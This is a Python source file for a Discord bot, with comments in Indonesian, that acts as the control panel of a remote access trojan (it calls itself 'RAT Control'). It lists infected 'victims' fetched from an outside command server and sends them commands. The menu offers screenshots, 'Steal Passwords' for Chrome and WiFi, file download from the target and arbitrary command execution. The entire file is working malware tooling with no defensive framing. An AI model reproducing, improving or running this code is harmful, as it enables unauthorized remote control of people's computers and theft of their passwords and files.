import discord
from discord.ext import commands
from discord import app_commands
import requests
import asyncio
import json
import os

# ============ AMBIL SECRET DARI ENVIRONMENT ============
SERVER = os.environ.get('SERVER_URL', 'https://hamud.pythonanywhere.com')
TOKEN = os.environ.get('DISCORD_TOKEN', '')

# ============ CEK TOKEN ============
if not TOKEN:
    print("❌ DISCORD_TOKEN tidak ditemukan! Tambahkan di Secrets.")
    exit(1)

# ============ INTENTS ============
intents = discord.Intents.default()
intents.message_content = True
bot = commands.Bot(command_prefix='!', intents=intents)

# ============ STORAGE ============
victims_cache = {}
selected_victim = {}
pending_command = {}
pending_download = {}

# ============ FUNGSI API ============
def get_victims():
    try:
        r = requests.get(f"{SERVER}/api/victims", timeout=5)
        if r.status_code == 200:
            victims = r.json()
            victims_cache.clear()
            for v in victims:
                victims_cache[v['victim_id']] = v
            return victims
        return []
    except Exception as e:
        print(f"Error get victims: {e}")
        return []

def send_command(victim_id, command):
    try:
        r = requests.post(f"{SERVER}/api/send_command", json={
            "victim_id": victim_id,
            "command": command,
            "source": "discord"
        }, timeout=5)
        return r.status_code == 200
    except Exception as e:
        print(f"Error send command: {e}")
        return False

# ============ DROPDOWN VICTIMS ============
class VictimSelect(discord.ui.Select):
    def __init__(self):
        victims = get_victims()
        options = []
        
        for v in victims[:25]:
            options.append(
                discord.SelectOption(
                    label=f"{v['hostname'][:30]}",
                    description=f"{v['ip']} | {v['os_info'][:15]}",
                    value=v['victim_id'],
                    emoji="🖥️"
                )
            )
        
        if not options:
            options.append(
                discord.SelectOption(
                    label="No victims connected",
                    description="Tunggu agent jalan",
                    value="none",
                    emoji="❌"
                )
            )
        
        super().__init__(
            placeholder="Pilih target...",
            min_values=1,
            max_values=1,
            options=options
        )
    
    async def callback(self, interaction: discord.Interaction):
        if self.values[0] == "none":
            await interaction.response.send_message("❌ Belum ada target yang terhubung", ephemeral=True)
            return
        
        selected_victim[str(interaction.user.id)] = self.values[0]
        
        victim_info = victims_cache.get(self.values[0], {})
        embed = discord.Embed(
            title="✅ Target Terpilih",
            description=f"**{victim_info.get('hostname', 'Unknown')}**\nIP: `{victim_info.get('ip', '?')}`\nOS: `{victim_info.get('os_info', '?')}`",
            color=0x2b2d31
        )
        embed.set_footer(text="Pilih perintah dari dropdown di bawah")
        
        await interaction.response.edit_message(content=None, embed=embed, view=CommandView())

class VictimView(discord.ui.View):
    def __init__(self):
        super().__init__(timeout=60)
        self.add_item(VictimSelect())
        self.add_item(RefreshButton())

class RefreshButton(discord.ui.Button):
    def __init__(self):
        super().__init__(label="🔄 Refresh", style=discord.ButtonStyle.secondary)
    
    async def callback(self, interaction: discord.Interaction):
        victims = get_victims()
        if not victims:
            await interaction.response.send_message("❌ Tidak ada target", ephemeral=True)
        else:
            await interaction.response.edit_message(view=VictimView())

# ============ DROPDOWN COMMANDS ============
class CommandSelect(discord.ui.Select):
    def __init__(self):
        options = [
            discord.SelectOption(label="System Info", description="whoami, ipconfig, systeminfo", value="info", emoji="📊"),
            discord.SelectOption(label="Screenshot", description="Capture layar", value="screenshot", emoji="📸"),
            discord.SelectOption(label="Steal Passwords", description="Chrome + WiFi", value="steal", emoji="🔐"),
            discord.SelectOption(label="List Directory", description="ls path", value="ls", emoji="📁"),
            discord.SelectOption(label="Download File", description="Ambil file dari target", value="download", emoji="⬇️"),
            discord.SelectOption(label="Execute", description="Jalankan perintah", value="exec", emoji="⚡"),
            discord.SelectOption(label="Custom", description="Ketik perintah sendiri", value="custom", emoji="✏️")
        ]
        
        super().__init__(
            placeholder="Pilih perintah...",
            min_values=1,
            max_values=1,
            options=options
        )
    
    async def callback(self, interaction: discord.Interaction):
        user_id = str(interaction.user.id)
        victim_id = selected_victim.get(user_id)
        
        if not victim_id:
            await interaction.response.send_message("❌ Pilih target dulu dari dropdown Victims", ephemeral=True)
            return
        
        choice = self.values[0]
        
        if choice == "info":
            for cmd in ["whoami", "ipconfig", "systeminfo | findstr /i \"boot\""]:
                send_command(victim_id, cmd)
                await asyncio.sleep(0.5)
            await interaction.response.send_message("✅ System info commands sent", ephemeral=True)
        
        elif choice == "screenshot":
            send_command(victim_id, "screenshot")
            await interaction.response.send_message("📸 Screenshot captured. Cek web dashboard.", ephemeral=True)
        
        elif choice == "steal":
            send_command(victim_id, "steal")
            await interaction.response.send_message("🔐 Password stealing started. Cek web dashboard.", ephemeral=True)
        
        elif choice == "ls":
            pending_command[user_id] = ("ls", victim_id)
            await interaction.response.send_message("📁 Masukkan path folder:\nContoh: `C:\\Users`", ephemeral=True)
        
        elif choice == "download":
            pending_command[user_id] = ("download", victim_id)
            await interaction.response.send_message("⬇️ Masukkan path file:\nContoh: `C:\\Users\\file.txt`", ephemeral=True)
        
        elif choice == "exec":
            pending_command[user_id] = ("exec", victim_id)
            await interaction.response.send_message("⚡ Masukkan perintah:\nContoh: `whoami` atau `dir`", ephemeral=True)
        
        elif choice == "custom":
            pending_command[user_id] = ("custom", victim_id)
            await interaction.response.send_message("✏️ Ketik perintah apapun:", ephemeral=True)

class CommandView(discord.ui.View):
    def __init__(self):
        super().__init__(timeout=120)
        self.add_item(CommandSelect())
        self.add_item(RefreshButton())

# ============ MODAL UNTUK CUSTOM PATH ============
class PathModal(discord.ui.Modal):
    def __init__(self, title: str, cmd_type: str, victim_id: str):
        super().__init__(title=title)
        self.cmd_type = cmd_type
        self.victim_id = victim_id
        self.add_item(discord.ui.TextInput(label="Path / Command", placeholder="C:\\Users or whoami", style=discord.TextStyle.short))
    
    async def on_submit(self, interaction: discord.Interaction):
        value = self.children[0].value
        if self.cmd_type == "ls":
            full_cmd = f"ls {value}"
        elif self.cmd_type == "download":
            full_cmd = f"download {value}"
        elif self.cmd_type == "exec":
            full_cmd = value
        elif self.cmd_type == "custom":
            full_cmd = value
        else:
            full_cmd = value
        
        send_command(self.victim_id, full_cmd)
        await interaction.response.send_message(f"✅ Command sent: `{full_cmd[:50]}`", ephemeral=True)

# ============ BOT COMMANDS ============
@bot.command(name='menu')
async def show_menu(ctx):
    """Tampilkan menu kontrol"""
    victims = get_victims()
    if not victims:
        await ctx.send("❌ Tidak ada target terhubung. Tunggu agent.exe jalan.")
        return
    
    embed = discord.Embed(
        title="🎮 Control Panel",
        description="Gunakan dropdown di bawah",
        color=0x2b2d31
    )
    embed.add_field(name="📡 Target", value=f"{len(victims)} connected", inline=True)
    embed.add_field(name="🌐 Server", value=SERVER.replace('https://', ''), inline=True)
    embed.set_footer(text="Pilih target, lalu pilih perintah")
    
    await ctx.send(embed=embed, view=VictimView())

@bot.command(name='victims')
async def list_all_victims(ctx):
    """Lihat semua target"""
    victims = get_victims()
    if not victims:
        await ctx.send("❌ Tidak ada target")
        return
    
    embed = discord.Embed(title="📡 Target List", color=0x2b2d31)
    for v in victims[:10]:
        embed.add_field(
            name=f"🖥️ {v['hostname']}",
            value=f"IP: {v['ip']}\nOS: {v['os_info']}\nID: `{v['victim_id'][:12]}...`",
            inline=False
        )
    await ctx.send(embed=embed)

@bot.command(name='exec')
async def direct_exec(ctx, victim_id: str = None, *, command: str = None):
    """!exec <id> <command> - langsung eksekusi"""
    if not victim_id or not command:
        await ctx.send("Usage: `!exec victim_id command`")
        return
    
    if send_command(victim_id, command):
        await ctx.send(f"✅ Command sent to `{victim_id[:12]}...`")
    else:
        await ctx.send("❌ Gagal mengirim command")

@bot.event
async def on_message(message):
    if message.author.bot:
        return
    
    user_id = str(message.author.id)
    
    # Handle pending commands
    if user_id in pending_command and message.content and not message.content.startswith('!'):
        cmd_type, victim_id = pending_command.pop(user_id)
        
        if cmd_type == "ls":
            full_cmd = f"ls {message.content}"
        elif cmd_type == "download":
            full_cmd = f"download {message.content}"
        else:
            full_cmd = message.content
        
        send_command(victim_id, full_cmd)
        await message.channel.send(f"✅ Command sent: `{full_cmd[:80]}`")
        return
    
    await bot.process_commands(message)

@bot.event
async def on_ready():
    print(f"✅ Bot online: {bot.user}")
    print(f"📡 Server: {SERVER}")
    await bot.change_presence(activity=discord.Activity(type=discord.ActivityType.watching, name="RAT Control"))

# ============ RUN ============
if __name__ == "__main__":
    print("Starting RAT Discord Bot...")
    bot.run(TOKEN)